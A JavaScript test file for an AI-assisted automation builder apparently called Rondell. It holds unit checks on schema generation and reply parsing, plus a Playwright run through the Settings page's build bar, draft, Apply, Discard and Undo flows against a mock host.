  ok(A.schemaFor(cat, "google", { need: 2, steps: [[{ type: "if", yesSteps: [{ type: "ai", panel: true, message: "{prompt}", continue: true }] }]] }).schema === "json"
    && A.schemaFor(cat, "google", { need: 2, steps: [[{ type: "if", yesSteps: [{ type: "ai", id: "s2", files: false }] }]] }).depth === 2, "a lane step with a pill-only field set: plain JSON; ids and false flags keep the schema");
}

// Ask AI that decides (docs/jev-and-find-on-screen.md): an edit's echo keeps its questions, input, model, lanes
// and (never shown, never sent) pictures; a check model is never swapped for a cloud one; what each question gives
{
  const cat = Object.assign(pageCat(), { checks: [{ id: "qwen", name: "Qwen" }] });
  cat.models = cat.models.concat({ id: "qwen", name: "Qwen", provider: "local", model: "qwen3.5:2b" });
  const ask = { type: "ai", id: "s2", model: "jev", input: "{s1.picture}", pics: { "rondel-pic-1": { format: "png", data: "UElDVFVSRQ==" } },
    questions: [{ id: "q1", kind: "find", name: "Logo", text: "Where is rondel-pic-1?" }, { id: "q3", kind: "sort", name: "Kind", text: "What kind?", named: true, choices: [{ name: "Food" }, { name: "Tools", about: "Things to fix with" }] }] };
  const open = { label: "Look", input: "none", steps: [{ type: "screenshot", id: "s1" }, ask, { type: "box", id: "s3", where: "{s2.q1}" }, { type: "if", id: "s4", source: "s2.q3_confidence", test: "above", n: 80, yesSteps: [{ type: "notify", text: "{s2.q3}" }] }] };
  const ec = Object.assign({}, cat, { pill: open });
  const v = A.systemParts(ec)[1], shownPill = JSON.parse(/^Open pill \(JSON\):\n(.+)$/m.exec(v)[1]);
  ok(!/UElDVFVSRQ|pics/.test(v) && v.includes("rondel-pic-1"), "the open pill's pictures stay on this PC: only their token in the wording");
  let r = A.parseReply(JSON.stringify({ action: "edit", pill: shownPill }), ec);
  const s2 = r.pill.steps[1];
  ok(r.ok && !r.warnings.length && s2.model === "jev" && s2.input === "{s1.picture}" && JSON.stringify(s2.questions) === JSON.stringify(ask.questions) && JSON.stringify(s2.pics) === JSON.stringify(ask.pics)
    && !("instruction" in s2) && !("message" in s2) && A.diffPill(open, r.pill, ec).changes === 0, "an edit's echo: questions, input, Jev and the pictures as they were, no change: " + JSON.stringify(s2) + " " + r.warnings.join(" | "));
  // a new one: its id, name, Sure at and lanes (one yes or no question); no model is Jev
  r = A.parseReply(JSON.stringify({ action: "create", pill: { label: "Code?", steps: [{ type: "ai", id: "s1", questions: JSON.stringify([{ kind: "yesno", text: "Is it  code?" }]), sure: 70, yesSteps: [{ type: "notify", text: "{s1.q1} {s1.q1_confidence}" }] }] } }), cat);
  const c = r.pill.steps[0];
  ok(r.ok && !r.warnings.length && c.model === "jev" && c.input === "{selection}" && JSON.stringify(c.questions) === JSON.stringify([{ id: "q1", kind: "yesno", name: "Is it code", text: "Is it  code?" }])
    && c.sure === 70 && !("no" in c) && c.yesSteps[0].type === "notify", "questions as JSON text, Jev, its lane: " + JSON.stringify(c) + " " + r.warnings.join(" | "));
  const one = (st) => A.parseReply(JSON.stringify({ action: "create", pill: { label: "A", steps: [st] } }), cat);
  r = one({ type: "ai", model: "haiku", questions: [{ kind: "yesno", text: "Q?" }] });
  ok(r.pill.steps[0].model === "haiku" && r.warnings.some((w) => /takes model "jev", not/.test(w)), "a writing model on a deciding step: kept and a repair, never the default in its place");
  r = one({ type: "ai", model: "Qwen", questions: [{ kind: "yesno", text: "Q?" }] });
  ok(r.pill.steps[0].model === "Qwen" && r.warnings.some((w) => /takes model "jev", not “Qwen”/.test(w)), "a model on this PC is no decision model: a repair (it never becomes Jev)");
  r = A.parseReply(JSON.stringify({ action: "create", pill: { label: "Y", steps: [c, { type: "if", source: "s1.q1", test: "is", values: ["Yes"] }] } }), cat);
  ok(r.ok && !r.warnings.length && JSON.stringify(r.pill.steps[1].values) === '["Yes"]' && r.pill.steps[1].test === "is" && /is: \["Yes"\] or \["No"\] on a yes\/no answer/.test(A.systemPrompt(cat)), "an If on a yes or no answer: is Yes, as the prompt teaches: " + r.warnings.join(" | "));
  r = one({ type: "ai", questions: [{ id: "q2", kind: "rate", text: "How?" }, { id: "q2", kind: "nope", text: "Two" }, { text: "" }, { id: "", kind: "find" }, { id: "" }, 7] });
  ok(r.pill.steps[0].model === "jev" && r.pill.steps[0].questions.map((q) => q.id + ":" + q.kind + ":" + q.name).join() === "q2:rate:How,q3:yesno:Two,q4:yesno:Question 3,:find:Question 4,q5:yesno:Question 5"
    && ["has no levels", "isn't a kind of question", "isn't an object", "needs a picture as input"].every((x) => r.warnings.some((w) => w.includes(x))), "ids: kept, the next for a repeat or none, \"\" once; no model: Jev: " + JSON.stringify(r.pill.steps[0].questions) + " " + r.warnings.join(" | "));
  r = one({ type: "ai", model: "haiku", instruction: "Rewrite.", input: "{selection}", yes: "show", sure: 0, yesSteps: [{ type: "paste" }] });
  ok(!["input", "yes", "sure", "yesSteps"].some((k) => k in r.pill.steps[0]) && r.warnings.some((w) => /Ignored yesSteps on .* without questions/.test(w)), "a writing step: no deciding fields, a lane is a repair");
  ok(one({ type: "ai", model: "jev", input: "{picture}", questions: [{ id: "q1", kind: "find", text: "x" }], ifNotFound: "continue" }).pill.steps[0].ifNotFound === "continue"
    && !("ifNotFound" in one({ type: "ai", model: "haiku", instruction: "x", ifNotFound: "continue" }).pill.steps[0]), "a find question's If not found kept; a writing step has none");
  // references to what the questions give: new ids, a legacy one's old keys
  const refs = (steps) => { const w = []; A.checkRefs(steps, cat, (x) => w.push(x)); return w; };
  ok(!refs(open.steps).length && !refs([{ type: "screenshot", id: "s1" }, { type: "ai", id: "s2", model: "jev", input: "{s1.picture}", questions: [{ id: "", kind: "find" }] }, { type: "click", where: "{s2.spot}" }, { type: "notify", text: "{s2.x} {s2.spot_cx} {s2.found} {s2.confidence}" }]).length
    && !refs([{ type: "ai", id: "s1", questions: [{ id: "", kind: "yesno" }, { id: "q2", kind: "rate" }] }, { type: "notify", text: "{s1.decision} {s1.q2} {s1.q2_confidence}" }]).length, "references to a question's keys, legacy ones too, and a picture as its input");
  ok(refs([{ type: "ai", id: "s1", questions: [{ id: "q1", kind: "yesno" }] }, { type: "notify", text: "{s1.q2} {s1.answer}" }]).length === 2, "a question it hasn't, or a writing step's answer: warned");
  ok(A.riskOf({ type: "ai", model: "jev", input: "{s1.picture}", questions: [] }, true) === "Sends a screenshot to TypeSafe" && A.riskOf({ type: "ai", model: "jev", input: "{selection}", questions: [{ kind: "find" }] }) === "Sends a screenshot to TypeSafe"
    && A.riskOf({ type: "ai", model: "jev", input: "{selection}", questions: [{ kind: "yesno" }] }, true) === null && A.riskOf({ type: "ai", model: "qwen", input: "{s1.picture}", questions: [] }, true) === null, "risk: a picture to Jev only");
  const top = A.buildSchema(cat, "google", 2).properties.pill.properties.steps.items.anyOf.find((x) => x.properties.type.enum[0] === "ai");
  const lane = A.buildSchema(cat, "google", 2).properties.pill.properties.steps.items.anyOf.find((x) => x.properties.type.enum[0] === "if").properties.yesSteps.items.anyOf.find((x) => x.properties.type.enum[0] === "ai");
  ok(["questions", "input", "sure", "ifNotFound"].every((k) => top.properties[k] && !lane.properties[k]) && !top.properties.yes && !top.properties.yesSteps && top.properties.model.enum.includes("jev") && top.properties.model.enum.includes("qwen"),
    "the schema: its deciding fields in the pill's own steps, no lanes (Gemini's limit), Jev and the model on this PC as models");
  ok(A.schemaFor(cat, "google", { steps: [open.steps] }).depth === 2 && A.schemaFor(cat, "google", { steps: [[{ type: "ai", questions: [], yesSteps: [{ type: "paste" }] }]] }).schema === "json", "a pill with an Ask AI keeps the schema; one with its lanes gets plain JSON");
}

// What a model makes (cat.makes, the page's S.makes): aiMade, steps.js's twin; what such a step gives others; its cost. The
// builder still never picks such a model, and its recipe shows the chain on the default one
{
  const page = require("./agent-eval.catalog.json");
  const cat = { ...page, models: [...page.models, { id: "sun", name: "Sunburst", provider: "openai", model: "gpt-image-2.5-sunburst" }, { id: "say", name: "Speech", provider: "google", model: "gemini-3.8-flash-tts" }],
    makes: { sun: { outs: ["picture"], takes: true }, say: { outs: ["audio"], takes: false } } };
  const made = { type: "ai", id: "s1", model: "sun", message: "A fox" }, said = { type: "ai", id: "s1", model: "say", message: "Hello" }, wrote = { type: "ai", id: "s1", model: page.defaultModel, instruction: "x", message: "A fox" };
  const refs = (steps) => { const w = []; A.checkRefs(steps, cat, (x) => w.push(x)); return w; };
  for (const c of JSON.parse(fs.readFileSync(path.join(__dirname, "fixtures", "generate", "gives.json"), "utf8"))) {
    const got = A.aiMade({ type: "ai", model: "m" }, { makes: { m: { outs: c.outs } } }).map((f) => f.key);
    ok([...got, "answer"].join() === c.gives.join(), `aiMade on ${c.model}: ${got}`);
  }
  ok(!A.aiMade(made, {}).length, "before the makes come: text only");
  const takers = [["paste", "text"], ["copy", "text"], ["savefile", "text"], ["note", "what"]];
  for (const [type, k] of takers) {
    ok(!refs([made, { type, [k]: "{s1.picture}" }]).length && !refs([said, { type, [k]: "{s1.file}" }]).length, `${type}'s ${k} takes what a model made, alone`);
    ok(refs([made, { type, [k]: "Look: {s1.picture}" }]).length === 1 && refs([said, { type, [k]: "Hear: {s1.file}" }]).length === 1, `beside text in ${type}'s ${k}: warned`);
  }
  ok(/picture is a picture, text takes text/.test(refs([made, { type: "notify", text: "{s1.picture}" }]).join()), "a picture in another step's text: warned: " + refs([made, { type: "notify", text: "{s1.picture}" }]).join());
  ok(/file is a file, text takes text/.test(refs([said, { type: "notify", text: "{s1.file}" }]).join()), "a file in another step's text: warned: " + refs([said, { type: "notify", text: "{s1.file}" }]).join());
  ok(refs([wrote, { type: "paste", text: "{s1.picture}" }]).length === 1 && refs([made, { type: "paste", text: "{s1.file}" }]).length === 1, "a key that model doesn't give: warned");
  ok(!refs([made, { type: "paste", text: "{s1.answer}" }]).length && !refs([wrote, { type: "paste", text: "{s1.answer}" }]).length, "an answer, as ever");

  ok(A.costOf(made, cat) === "Costs money each run" && A.costOf(said, cat) === "Costs money each run" && A.costOf(wrote, cat) === null && A.costOf({ type: "paste" }, cat) === null, "costOf: a model that makes something");
  ok(A.costOf({ type: "ai", model: "sun", questions: [{ id: "q1", kind: "yesno" }] }, cat) === null, "a deciding step has no such cost");
  ok(A.risks([made], cat).includes("Costs money each run") && A.risks([{ type: "if", source: "selection", test: "link", yesSteps: [said] }], cat).includes("Costs money each run") && !A.risks([wrote], cat).length, "risks lists it, in lanes too");
  ok(!A.risks([made], page).length, "not known to make anything: no cost said");

  const reply = (model) => A.parseReply(JSON.stringify({ action: "create", pill: { label: "Make", steps: [{ type: "ask", id: "s1", mode: "type", question: "What?" }, { type: "ai", id: "s2", model, message: "{s1.text}" }, { type: "paste", text: "{s2.answer}" }] } }), { ...cat, asked: "make a picture of what I type" });
  ok(reply("sun").pill.steps[1].model === page.defaultModel, "asked for a picture, no model named: still the default, never picks an image model");
  ok(A.parseReply(JSON.stringify({ action: "create", pill: { label: "Make", steps: [{ type: "ai", id: "s1", model: "sun", message: "A fox" }] } }), { ...cat, asked: "make a picture with sunburst" }).pill.steps[0].model === "sun", "named by the user: kept");
  const sys = A.systemPrompt(cat), line = sys.split("\n").find((l) => l.startsWith("Make with AI: "));
  ok(line && line.includes('"text":"{s2.answer}"') && line.includes('"message":"{s1.text}"') && !/"model"/.test(line), "the recipe teaches the chain and names no model: " + line);
  ok(sys.split("\n").some((l) => l.startsWith("Dictate and polish: ")), "the spoken one stays an example");
  ok(/A model that makes pictures, sound or video gives picture or file/.test(sys), "the prompt says what such a model gives");
}

console.log(n + " unit checks passed");

// The bar on the Settings page
if (!process.env.PLAYWRIGHT && !process.env.CHROMIUM) { try { require.resolve("playwright"); } catch (e) { console.log("playwright not found: skipped the page"); process.exit(0); } }
const { chromium } = require(process.env.PLAYWRIGHT || "playwright");
const { poll, pause, until, answerLeave } = require("./lib/wait");
const { launch } = require("./lib/browser");
const page = "file://" + path.join(__dirname, "..", "settings", "index.html") + "#still=1";
const REPLY = 600;   // the mock host answers a build after 600 ms (mock.js agentBuild): runFor(REPLY) skips that wait
(async () => {
  require("fs").mkdirSync(out, { recursive: true });
  const browser = await launch(chromium, { fast: true });
  const p = await browser.newPage({ viewport: { width: 1200, height: 900 } });
  const errors = [], sent = [];
  let reading = 0;   // agentBuild lines still on their way into sent
  p.on("pageerror", (e) => errors.push(e.message));
  p.on("console", async (m) => { if (m.text().startsWith("[mock host] agentBuild")) { reading++; sent.push(await m.args()[1].jsonValue()); reading--; } });
  // every agentBuild line the page logged before now is in sent (they come ahead of an evaluate's answer)
  const logged = async () => { await p.evaluate(() => 0); await poll(() => !reading, { what: "the mock host's agentBuild lines" }); };
  await p.clock.install();   // time flows as usual; runFor and fastForward skip the waits (the mock's replies, a rate limit's countdown, a reply that never comes)
  // the defaults with their presets (Haiku and Sonnet, as a key makes them) and the builder's Google key; without the
  // stock Translate, so the built one is the only pill that opens Google Translate
  const S1 = withPresets(withOldRings(JSON.parse(fs.readFileSync(path.join(__dirname, "..", "Rondell.defaults.json"), "utf8"))));
  S1.providers.google = { keySource: "env", env: "GEMINI_API_KEY", key: "" };
  const t1 = S1.rings.find((r) => r.id === "text");
  t1.pills = t1.pills.filter((x) => x.id !== "sel_translate");
  await p.addInitScript((s) => { window.rondellMock = { settings: s }; }, S1);
  await p.goto(page);
  await p.waitForSelector(".nav-rings");
  await p.click(".nav-rings .nav-ring:has-text('Text')");
  await p.waitForSelector(".ag-in");
  ok((await p.getAttribute(".ag-in", "placeholder")) === "Describe a new pill…", "create mode without an open pill");
  ok(!(await p.$(".ag-model")), "no model picker: the builder always uses Gemini");
  // a reply with an old Ask Jev step and an If whose conds are JSON text, through the page's own migration (state.js normSteps)
  const real = await p.evaluate((t) => { const r = RondellAgent.parseReply(t, agentCatalog()); return { ok: r.ok, w: r.warnings, ifs: r.ok && r.pill.steps[1] }; },
    JSON.stringify({ action: "create", pill: { label: "J", steps: [{ type: "jev", id: "s1", question: "Scam?" }, { type: "if", conds: condsText }] } }));
  ok(real.ok && !real.w.length && real.ifs.match === "all" && JSON.stringify(real.ifs.conds.map((c) => c.source)) === '["s1.decision","s1.confidence"]', "the page's migration keeps conds sent as JSON text: " + JSON.stringify(real));
  // 1. Idle: Build waits for text, the text has a limit
  ok((await p.isDisabled(".ag-go")) && (await p.getAttribute(".ag-in", "maxlength")) === "2000", "idle: Build is disabled while the bar is empty; 2000 characters at most");
  await p.fill(".ag-in", "x");
  ok(!(await p.isDisabled(".ag-go")), "and enabled with text");
  await p.fill(".ag-in", "");
  // The builder's row is the container (--s1, the --hair rim, radius 20), the bar flat in it, no icon; Build the primary, 32 high
  await p.evaluate(() => document.activeElement && document.activeElement.blur());
  const look = await p.$eval(".ag-bar", (e) => { const c = getComputedStyle(e), w = getComputedStyle(e.closest(".ag-wrap")); return { base: c.backgroundColor, layer: c.backgroundImage, rim: c.boxShadow, b: c.borderTopWidth, box: w.backgroundColor, boxRim: w.boxShadow, boxR: w.borderRadius }; });
  ok(look.base === "rgba(0, 0, 0, 0)" && look.layer === "none" && look.rim === "none" && look.b === "0px" && look.box === "rgba(255, 255, 255, 0.05)" && /0px 0px 0px 0\.5px inset/.test(look.boxRim) && look.boxR === "20px" && (await p.$$(".ag-bar > .i")).length === 0,
    "the bar is flat in its container (--s1, a hairline, radius 20), no icon: " + JSON.stringify(look));
  // Build is always the primary: the shared .btn[disabled] dims it to 40 % while it can't send (empty; the countdown below)
  const goLook = () => p.$eval(".ag-go", (e) => { const g = getComputedStyle(e); return { h: g.height, bg: g.backgroundColor, ink: g.color, op: g.opacity, off: e.disabled, primary: e.classList.contains("primary") }; });
  const accent = await p.evaluate(() => { const d = document.createElement("div"); d.style.background = "var(--accent)"; document.body.append(d); const c = getComputedStyle(d).backgroundColor; d.remove(); return c; });
  const empty = await goLook();
  ok(empty.h === "32px" && empty.primary && empty.bg === accent && empty.off && empty.op === "0.4", "empty: the primary, 32 high, disabled at 40 %: " + JSON.stringify(empty));
  await p.fill(".ag-in", "x");
  const typed = await goLook();
  ok(typed.primary && typed.bg === accent && !typed.off && typed.op === "1", "with text: the primary, enabled: " + JSON.stringify(typed));
  await p.fill(".ag-in", "");
  await p.focus(".ag-in");
  ok((await p.$eval(".ag-bar", (e) => [getComputedStyle(e.closest(".ag-wrap")).boxShadow.includes("rgba(255, 255, 255, 0.3)"), getComputedStyle(e).outlineStyle].join())) === "true,none", "focused: its container wears a --line-hi rim, no outline");
  await p.screenshot({ path: path.join(out, "agent-bar.png") });
  // a compact bar, centred in its column; the text is 16 px in from the left, Build 6 px from the right edge (a 32 px button in a 44 px bar)
  const geo = () => p.evaluate(() => {
    const r = (s) => document.querySelector(s).getBoundingClientRect(), bar = r(".ag-bar"), go = r(".ag-go"), inp = r(".ag-in"), col = r(".agent");
    const pad = parseFloat(getComputedStyle(document.querySelector(".ag-in")).paddingLeft);
    return { w: bar.width, wrap: document.querySelector(".ag-wrap").getBoundingClientRect().width, left: inp.left + pad - bar.left, right: bar.right - go.right, off: (bar.left - col.left) - (col.right - bar.right), h: bar.height };
  });
  const g = await geo();
  ok(g.w === g.wrap - 16, "the bar fills its container, padded 8: " + JSON.stringify(g));
  ok(Math.abs(g.left - 16) <= 1 && Math.abs(g.right - 6) <= 1, `the text is inset 16 px and Build 6 px: ${g.left} vs ${g.right}`);
  ok(Math.abs(g.off) <= 1 && g.h === 44, "centred, 44 px high: " + JSON.stringify(g));
  await p.screenshot({ path: path.join(out, "settings-builder-bar.png"), clip: { x: 0, y: 0, width: 1200, height: 900 } });
  await p.setViewportSize({ width: 1700, height: 900 });
  const wide = await geo();
  ok(wide.w === wide.wrap - 16 && wide.w > g.w, "and still fills it on a wide window: " + JSON.stringify(wide));
  await p.setViewportSize({ width: 1200, height: 900 });

  const pills = () => p.$$eval(".rpill", (b) => b.map((x) => x.textContent.trim()));
  const before = await pills();
  // what a save would write (state.js savePayload): the draft never in it before Apply
  const saved = () => p.evaluate(() => JSON.stringify(savePayload().rings));
  const texts = (sel) => p.$$eval(sel, (l) => l.map((x) => x.textContent));
  // what a step lacks: its warn marks' messages (one per field, several joined with ". ")
  const needs = () => p.$$eval(".insp .df-need:not([hidden])", (l) => l.flatMap((m) => document.getElementById(m.getAttribute("aria-describedby")).textContent.split(". ")));
  const sayIt = async (t) => { await p.fill(".ag-in", t); await p.press(".ag-in", "Enter"); };
  const saveIfAsked = () => answerLeave(p);
  const savedBefore = await saved();
  await pause(p);   // the reply waits on the page's clock: the busy state lasts through its checks, however slow they are
  await p.fill(".ag-in", "translate the selection to German with Google Translate");
  const goIdle = await p.$eval(".ag-go", (e) => e.getBoundingClientRect().width);
  await p.press(".ag-in", "Enter");
  await p.waitForSelector(".ag-bar.busy");
  ok((await p.getAttribute(".ag-in", "readonly")) !== null && (await p.inputValue(".ag-in")) === "translate the selection to German with Google Translate", "2. busy: the text stays in the bar, read-only");
  const busyBar = await p.evaluate(() => { const f = document.querySelector(".ag-bar.busy"), go = f.querySelector(".ag-go"), st = f.querySelector(".sr-only[role=status]");
    return { go: [go.textContent, go.type, go.disabled, go.classList.contains("ghost"), go.classList.contains("busy")].join(), st: st && st.textContent, aria: f.getAttribute("aria-busy"), kids: [...document.querySelector(".ed-agent").children].map((k) => k.className).join("|"), focus: document.activeElement.classList.contains("ag-in") }; });
  ok(busyBar.go === "Cancel,button,false,true,true" && busyBar.st === "Building…" && busyBar.aria === "true" && busyBar.kids === "ag-bar busy" && busyBar.focus,
    "busy: Build is a ghost .busy Cancel, a hidden status says Building…, aria-busy, no row around the bar, the bar keeps focus: " + JSON.stringify(busyBar));
  // the shared spinner, the word hidden; on hover or keyboard focus the word and no spinner; the spot keeps one width throughout
  const goState = () => p.$eval(".ag-go", (e) => { const c = getComputedStyle(e), a = getComputedStyle(e, "::after"); return { ink: c.color, w: e.getBoundingClientRect().width, hit: c.pointerEvents, after: a.content, inW: document.querySelector(".ag-in").getBoundingClientRect().width }; });
  const t1Ink = await p.evaluate(() => { const d = document.createElement("div"); d.style.color = "var(--t1)"; document.body.append(d); const c = getComputedStyle(d).color; d.remove(); return c; });
  const spun = await goState();
  ok(spun.ink === "rgba(0, 0, 0, 0)" && spun.after !== "none" && spun.hit === "auto", "busy: a spinner, transparent text, still clickable: " + JSON.stringify(spun));
  await p.hover(".ag-go");
  await until(p, (ink) => getComputedStyle(document.querySelector(".ag-go")).color === ink, t1Ink, { what: "Cancel's word on hover" });
  const hovered = await goState();
  ok(hovered.after === "none", "hover: the word Cancel, no spinner: " + JSON.stringify(hovered));
  await p.mouse.move(0, 0);
  await until(p, () => getComputedStyle(document.querySelector(".ag-go")).color === "rgba(0, 0, 0, 0)", null, { what: "the spinner back after hover" });
  await p.keyboard.press("Tab");
  await until(p, (ink) => document.activeElement.classList.contains("ag-go") && getComputedStyle(document.activeElement).color === ink, t1Ink, { what: "Cancel's word on keyboard focus" });
  ok((await goState()).after === "none", "keyboard focus: the word Cancel, no spinner");
  await p.focus(".ag-in");
  // (the idle bar is the ring page's, the busy one the editor's: only the button compares across them)
  ok(goIdle === spun.w && spun.w === hovered.w && goIdle === 72 && spun.inW === hovered.inW, "one width for Build, spinner and Cancel, the input doesn't move: " + JSON.stringify([goIdle, spun, hovered]));
  // a new pill opens in the editor at once, empty, and builds there; it is in no save (N59)
  ok((await p.isVisible(".pill-panel.editor")) && (await p.inputValue("#pillName")) === "" && !(await p.$(".pill-panel.editor .step")) && (await saved()) === savedBefore, "a create opens the editor on the empty draft before the reply");
  // the travelling glow: its ::before animates transform only (P3), linear, looping (read from its rule: #still=1 stops it)
  const css = fs.readFileSync(path.join(__dirname, "..", "settings", "settings.css"), "utf8");
  const glowRule = (css.match(/\n\.ag-bar\.busy::before \{([^}]*)\}/) || [])[1] || "", anim = (glowRule.match(/animation: ([\w-]+) [^;]*/) || [""]);
  const frames = (css.match(new RegExp("@keyframes " + anim[1] + " \\{([\\s\\S]*?)\\n\\}")) || [])[1] || "";
  const glow = { anim: anim[0], props: [...new Set([...frames.matchAll(/([\w-]+):/g)].map((x) => x[1]))].join() };
  ok(/linear infinite/.test(glow.anim) && glow.props === "transform", "the busy bar's glow loops on transform only: " + JSON.stringify(glow));
  // the glow is a soft --t2 round light on the edge (brighter than the focus rim): the cover keeps the bar's surface inside it
  const cover = await p.$eval(".ag-bar.busy", (e) => { const a = getComputedStyle(e, "::after"), b = getComputedStyle(e, "::before"); return { inset: a.inset, bg: a.backgroundImage.includes("rgba(238, 234, 227, 0.1)") && a.backgroundColor, glow: b.backgroundImage }; });
  ok(cover.inset === "1px" && cover.bg === "rgb(23, 23, 22)" && cover.glow.includes("rgb(170, 168, 164)"), "only the 1 px edge shows the --t2 glow: " + JSON.stringify(cover));
  await p.clock.runFor(REPLY);
  await p.clock.resume();
  await p.waitForSelector(".ag-draft");
  // the built pill opens in the pill editor as a draft, its box under the bar; nothing is saved or put in the ring before Apply
  ok((await p.inputValue("#pillName")) === "Translate" && (await p.isVisible(".pill-panel.editor .step")), "a new pill opens in the editor as a draft");
  ok((await p.textContent(".pill-panel .step-sum")).startsWith("Open a website · translate.google.com/?sl=auto&tl=de"), "its step card, the address without its scheme: " + await p.textContent(".pill-panel .step-sum"));
  ok((await p.textContent(".ag-draft")) === "DiscardApply", "under the bar only Discard and Apply: no notice, no text");
  ok((await saved()) === savedBefore && !(await p.evaluate(() => JSON.stringify(undoState()).includes("translate.google"))), "N59: the draft is in no save and no Undo before Apply");
  await p.evaluate(() => { flushSave(); keepPlaces(); });
  ok((await saved()) === savedBefore && !(await p.$(".ed-acts")) && (await p.isHidden(".undo-b")), "Save and the window going away keep no draft; it has no pill actions or Undo");
  const drafted = await p.evaluate(() => { const ag = document.querySelector(".ed-agent"); return { kids: [...ag.children].map((k) => k.classList[0]).join(), foot: Math.round(ag.closest(".ag-wrap").getBoundingClientRect().bottom - ag.querySelector(".ag-draft").getBoundingClientRect().bottom) }; });
  ok(drafted.kids === "ag-join" && drafted.foot >= 0 && drafted.foot <= 8, "the draft's row joins the bar, inside its container's foot: " + JSON.stringify(drafted));
  await logged();
  const q = sent[0];
  ok(q && q.preset.provider === "google" && q.preset.model === "gemini-3.5-flash-lite" && q.modelId === "fast", "request names Gemini 3.5 Flash Lite; the AI steps' default model is the user's");
  ok((await p.inputValue(".ag-in")) === "", "the bar is emptied by a build that worked");
  ok(q.message === "translate the selection to German with Google Translate", "the request is the message");
  ok(Array.isArray(q.system) && q.system.length === 2 && q.system[1].startsWith("This request:"), "the system prompt in a stable and a volatile part");
  ok(["ai", "if", "paste", "open", "run"].every((t) => q.system[0].includes(`\n- ${t}: `)) && q.system[0].includes("- strong: Sonnet"), "the system prompt comes from the live catalog");
  ok(!q.system.join("\n").includes("Open pill"), "no open pill in create mode");
  const qs = JSON.parse(q.schema);
  ok(!qs.$defs && qs.properties.pill.properties.steps.items.anyOf.some((v) => v.properties.type.enum[0] === "if" && v.properties.yesSteps), "a Gemini schema for the reply, lanes included");
  ok(q.timeout === 45000, "and how long Rondell may take");
  ok(Object.keys(q).join() === "op,id,modelId,preset,system,schema,message,timeout" && Object.keys(q.preset).join() === "provider,model" && /"enum":\["fast","strong"/.test(q.schema), "the request's fields, nothing else; the model ids in the schema: " + Object.keys(q).join());
  await p.click(".ag-apply");
  ok(!(await p.isVisible(".ag-draft")) && (await p.inputValue("#pillName")) === "Translate" && (await p.isVisible(".ed-acts")), "Apply makes it the pill, the editor stays on it");
  await p.click(".ed-back");
  await saveIfAsked();
  ok(await p.isVisible(".rpill:has-text('Translate')") && (await saved()).includes("translate.google"), "Apply puts the pill on the ring");

  // Discard: a new pill's draft goes, back on the ring
  const ringBefore = await pills();
  await sayIt("translate to German");
  await p.clock.runFor(REPLY);
  await p.waitForSelector(".ag-draft");
  await p.click(".ag-draft .ag-discard");
  ok(!(await p.isVisible(".pill-panel.editor")) && (await pills()).join() === ringBefore.join() && !(await saved()).includes("To German"), "Discard: the draft goes and the ring is back as it was");
  // leaving the draft any other way asks first (askLeave's shared modal): Keep editing stays on it, Discard drops it
  await sayIt("translate to German");
  await p.clock.runFor(REPLY);
  await p.waitForSelector(".ag-draft");
  const draftModal = '.backdrop:not(.out) .modal:has(h2:text-is("Discard this pill?"))';
  for (const [what, sel] of [["Back", ".ed-back"], ["the ring chip", ".fs-ring"], ["another ring", ".nav-rings .nav-ring:not(.on)"], ["another page", ".nav-b:has-text('Models')"], ["the window's ×", "#closeBtn"]]) {
    await p.click(sel);
    await p.waitForSelector(draftModal);
    ok((await p.$$eval(`${draftModal} .modal-foot .btn`, (l) => l.map((x) => x.textContent))).join() === "Keep editing,Discard", `${what}: "Discard this pill?" with Keep editing and Discard`);
    await p.click(`${draftModal} .modal-foot .btn:text-is("Keep editing")`);
    await p.waitForFunction(() => !document.querySelector(".backdrop:not(.out)"));
    ok((await p.isVisible(".ag-draft")) && (await p.inputValue("#pillName")) === "To German" && !(await saved()).includes("To German"), `${what}: Keep editing stays on the draft`);
  }
  await p.click(".ed-back");
  await p.waitForSelector(draftModal);
  await p.mouse.move(5, 5);
  await p.screenshot({ path: path.join(out, "agent-discard-ask.png") });
  await p.click(`${draftModal} .modal-foot .btn:text-is("Discard")`);
  await p.waitForFunction(() => !document.querySelector(".pill-panel.editor"));
  ok((await pills()).join() === ringBefore.join() && !(await p.$(".ag-draft")), "Discard in the modal drops the draft and goes on (back on the ring)");

  // Edit mode: the open pill becomes the draft
  await p.click(".rpill:has-text('Improve')");
  ok((await p.getAttribute(".ag-in", "placeholder")) === "Change “Improve”…", "edit mode with an open pill");
  const savedImprove = await saved();
  await p.fill(".ag-in", "make it use Sonnet instead");
  await p.press(".ag-in", "Enter");
  await p.clock.runFor(REPLY);
  await p.waitForSelector(".ag-draft");
  ok((await p.textContent(".pill-panel .step-sum")).includes("Sonnet") && (await saved()) === savedImprove, "the editor shows the changed pill; the saved one is unchanged");
  ok(sent[sent.length - 1].system[1].includes('Open pill (JSON):\n{"label":"Improve"'), "the open pill goes to the model");
  await p.screenshot({ path: path.join(out, "agent-preview.png") });
  await p.click(".ag-draft .ag-discard");
  ok((await p.textContent(".pill-panel .step-sum")).includes("Haiku") && (await p.inputValue("#pillName")) === "Improve", "Discard puts the pill back, still open");
  await sayIt("make it use Sonnet instead");
  await p.clock.runFor(REPLY);
  await p.waitForSelector(".ag-draft");
  await p.click(".ag-apply");
  ok((await p.textContent(".pill-panel .step-sum")).includes("Sonnet"), "Apply changes the open pill");
  await p.click(".toast button:has-text('Undo')");
  ok((await p.textContent(".pill-panel .step-sum")).includes("Haiku"), "Undo puts it back");

  // a follow-up refines the draft; the Undo toast of an edit stays a while
  await p.fill(".ag-in", "use Sonnet, drop the paste and notify me");
  await p.press(".ag-in", "Enter");
  await p.clock.runFor(REPLY);
  await p.waitForSelector(".ag-draft");
  ok((await texts(".pill-panel .step-sum")).map((x) => x.split(" · ")[0]).join() === "Ask AI,Show a message", "the draft has the changed steps: " + (await texts(".pill-panel .step-sum")).join("|"));
  await p.screenshot({ path: path.join(out, "agent-diff.png") });
  await p.click(".ag-apply");
  await p.clock.runFor(8000);   // 8 s on the page's clock
  ok(await p.isVisible(".toast button:has-text('Undo')"), "Undo is still there after 8 s");
  await p.click(".toast button:has-text('Undo')");

  // Steps that run programs or send keys: no second click, nothing said under the bar (the program is the user's to pick)
  if (await p.isVisible(".ed-back")) await p.click(".ed-back");
  await saveIfAsked();
  const count = (await pills()).length;
  await p.fill(".ag-in", "open notepad and paste the selection into it");
  await p.press(".ag-in", "Enter");
  await p.clock.runFor(REPLY);
  await p.waitForSelector(".ag-draft");
  ok((await p.textContent(".ag-draft")) === "DiscardApply" && (await p.evaluate(() => pillById(S.pillId).steps[1].command)) === "", "no risk tags; the program is left for the user");
  await p.click(".ag-apply");
  await p.click(".ed-back");
  await saveIfAsked();
